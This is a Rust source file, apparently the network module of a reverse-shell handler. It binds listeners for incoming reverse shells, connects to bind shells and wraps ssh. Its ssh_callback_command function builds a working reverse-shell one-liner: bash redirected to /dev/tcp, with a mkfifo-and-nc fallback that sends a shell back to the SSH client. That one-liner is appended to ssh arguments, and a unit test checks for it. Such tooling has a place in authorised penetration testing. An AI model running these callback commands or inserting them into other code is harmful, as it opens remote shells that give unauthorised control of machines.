//! Network helpers: reverse listeners, bind connections, jump endpoints and SSH.

pub mod tls;

use std::net::{SocketAddr, TcpListener as StdTcpListener, ToSocketAddrs};
use std::time::Duration;

use mio::net::{TcpListener, TcpStream};
use mio::Token;

use crate::error::{Error, Result};
use crate::platform::Interfaces;
use crate::util::{color, paint};

/// A reverse-shell listener registered in the event loop.
pub struct Listener {
    /// Listener id (1-based counter).
    pub id: u32,
    /// Bound host.
    pub host: String,
    /// Bound port.
    pub port: u16,
    /// Whether accepted connections perform a TLS handshake.
    pub tls: bool,
    /// Jump endpoint strings.
    pub jump: Vec<String>,
    /// Event loop token.
    pub token: Token,
    /// Non-blocking listener socket.
    pub socket: TcpListener,
}

impl Listener {
    /// Bind a new listener on `host:port`.
    pub fn bind(
        id: u32,
        token: Token,
        host: &str,
        port: u16,
        jump: Vec<String>,
        tls: bool,
    ) -> Result<Self> {
        let addr = resolve_addr(host, port)?;
        let socket = socket2::Socket::new(
            socket2::Domain::for_address(addr),
            socket2::Type::STREAM,
            Some(socket2::Protocol::TCP),
        )
        .map_err(|e| Error::Net(format!("socket() failed: {e}")))?;
        let _ = socket.set_reuse_address(true);
        socket
            .bind(&addr.into())
            .map_err(|e| Error::Net(format!("could not bind {host}:{port}: {e}")))?;
        socket
            .listen(16)
            .map_err(|e| Error::Net(format!("could not listen on {host}:{port}: {e}")))?;
        socket
            .set_nonblocking(true)
            .map_err(|e| Error::Net(format!("set_nonblocking failed: {e}")))?;
        let std_listener: StdTcpListener = socket.into();
        let listener = TcpListener::from_std(std_listener);
        Ok(Listener {
            id,
            host: host.to_string(),
            port,
            tls,
            jump,
            token,
            socket: listener,
        })
    }

    /// Label shown in payload blocks and messages.
    pub fn label(&self) -> String {
        format!("TCPListener({}:{})", self.host, self.port)
    }

    /// Payload text for this listener.
    pub fn payloads(
        &self,
        interface_filter: Option<&str>,
        target_os: crate::payloads::TargetOs,
        interfaces: &Interfaces,
    ) -> String {
        crate::payloads::render_payloads(
            &self.label(),
            &self.host,
            self.port,
            &self.jump,
            &interfaces.pairs,
            target_os,
            interface_filter,
        )
    }
}

/// Resolve `host:port` to a socket address (DNS resolution may block; call
/// off the event loop when the host is not an IP literal).
pub fn resolve_addr(host: &str, port: u16) -> Result<SocketAddr> {
    let target = if host.contains(':') && !host.starts_with('[') {
        format!("[{}]:{}", host, port)
    } else {
        format!("{}:{}", host, port)
    };
    let mut addrs = target
        .to_socket_addrs()
        .map_err(|e| Error::Net(format!("cannot resolve {host}: {e}")))?;
    addrs
        .next()
        .ok_or_else(|| Error::Net(format!("cannot resolve {host}")))
}

/// Connect out to a bind shell, returning a non-blocking stream.
pub fn connect_bind(host: &str, port: u16, timeout: Duration) -> Result<TcpStream> {
    let addr = resolve_addr(host, port)?;
    let std_stream = std::net::TcpStream::connect_timeout(&addr, timeout)
        .map_err(|e| Error::Net(format!("could not connect to {host}:{port}: {e}")))?;
    std_stream
        .set_nodelay(true)
        .map_err(|e| Error::Net(format!("TCP_NODELAY failed: {e}")))?;
    std_stream
        .set_nonblocking(true)
        .map_err(|e| Error::Net(format!("set_nonblocking failed: {e}")))?;
    Ok(TcpStream::from_std(std_stream))
}

/// A parsed jump endpoint.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct JumpEndpoint {
    /// Host name or IP.
    pub host: String,
    /// Port (None = use listener port).
    pub port: Option<u16>,
}

/// Parse `host[:port]` jump arguments.
pub fn parse_jump(entries: &[String]) -> Vec<JumpEndpoint> {
    entries
        .iter()
        .map(|entry| {
            // Bracketed IPv6 [host]:port first; bare "[::1]" loses its
            // brackets (C8) and bare "::1" must stay a host.
            if entry.starts_with('[') && entry.ends_with(']') && entry.len() > 2 {
                return JumpEndpoint {
                    host: entry[1..entry.len() - 1].to_string(),
                    port: None,
                };
            }
            if let Some(close) = entry.rfind(']') {
                if entry.starts_with('[') && close < entry.len() - 1 {
                    let host = &entry[1..close];
                    let rest = &entry[close + 1..];
                    if let Some(port) = rest.strip_prefix(':') {
                        if let Ok(p) = port.parse::<u16>() {
                            return JumpEndpoint {
                                host: host.to_string(),
                                port: Some(p),
                            };
                        }
                    }
                    return JumpEndpoint {
                        host: host.to_string(),
                        port: None,
                    };
                }
            }
            // Bare literals with more than one colon are IPv6 hosts.
            if entry.matches(':').count() > 1 {
                return JumpEndpoint {
                    host: entry.clone(),
                    port: None,
                };
            }
            match entry.rsplit_once(':') {
                Some((host, port)) if !host.is_empty() && port.parse::<u16>().is_ok() => {
                    JumpEndpoint {
                        host: host.to_string(),
                        port: port.parse::<u16>().ok(),
                    }
                }
                _ => JumpEndpoint {
                    host: entry.clone(),
                    port: None,
                },
            }
        })
        .collect()
}

/// Format the listening banner with per-interface addresses for wildcard binds.
pub fn listener_banner(listener: &Listener, interfaces: &Interfaces) -> String {
    let mut line = format!(
        "Listening for reverse shells on {}:{}",
        paint(&listener.host, color::BLUE),
        paint(&listener.port.to_string(), color::ORANGE)
    );
    if listener.host == "0.0.0.0" {
        let ips: Vec<String> = interfaces
            .ips()
            .into_iter()
            .map(|ip| paint(&ip, color::CYAN))
            .collect();
        if !ips.is_empty() {
            line.push_str(&format!(" -> {}", ips.join(" - ")));
        }
    }
    line
}

/// Build the bash/fallback callback command appended to SSH mode arguments.
pub fn ssh_callback_command(port: u16) -> String {
    format!(
        "HOST=$(echo $SSH_CLIENT | cut -d' ' -f1); PORT={};printf \"(bash >& /dev/tcp/$HOST/$PORT 0>&1) &\"|bash ||printf \"(rm /tmp/_;mkfifo /tmp/_;cat /tmp/_|sh 2>&1|nc $HOST $PORT >/tmp/_) >/dev/null 2>&1 &\"|sh",
        port
    )
}

/// Run the system `ssh` binary with positional arguments.
///
/// Returns the exit status; the caller decides whether to enter the menu.
pub fn run_ssh(args: &[String]) -> Result<bool> {
    let status = std::process::Command::new("ssh")
        .args(args)
        .status()
        .map_err(|e| Error::Net(format!("could not execute ssh: {e}")))?;
    Ok(status.success())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_jump_endpoints() {
        let jumps = parse_jump(&["jump.example:2222".to_string(), "10.0.0.1".to_string()]);
        assert_eq!(
            jumps[0],
            JumpEndpoint {
                host: "jump.example".to_string(),
                port: Some(2222)
            }
        );
        assert_eq!(jumps[1].port, None);
    }

    #[test]
    fn bind_listener_on_free_port() {
        let listener =
            Listener::bind(1, Token(0), "127.0.0.1", 0, Vec::new(), false).expect("bind");
        assert_eq!(listener.host, "127.0.0.1");
    }

    #[test]
    fn ssh_callback_includes_ip_and_port() {
        let cmd = ssh_callback_command(4444);
        assert!(cmd.contains("PORT=4444"));
        assert!(cmd.contains("/dev/tcp/$HOST/$PORT"));
    }
}
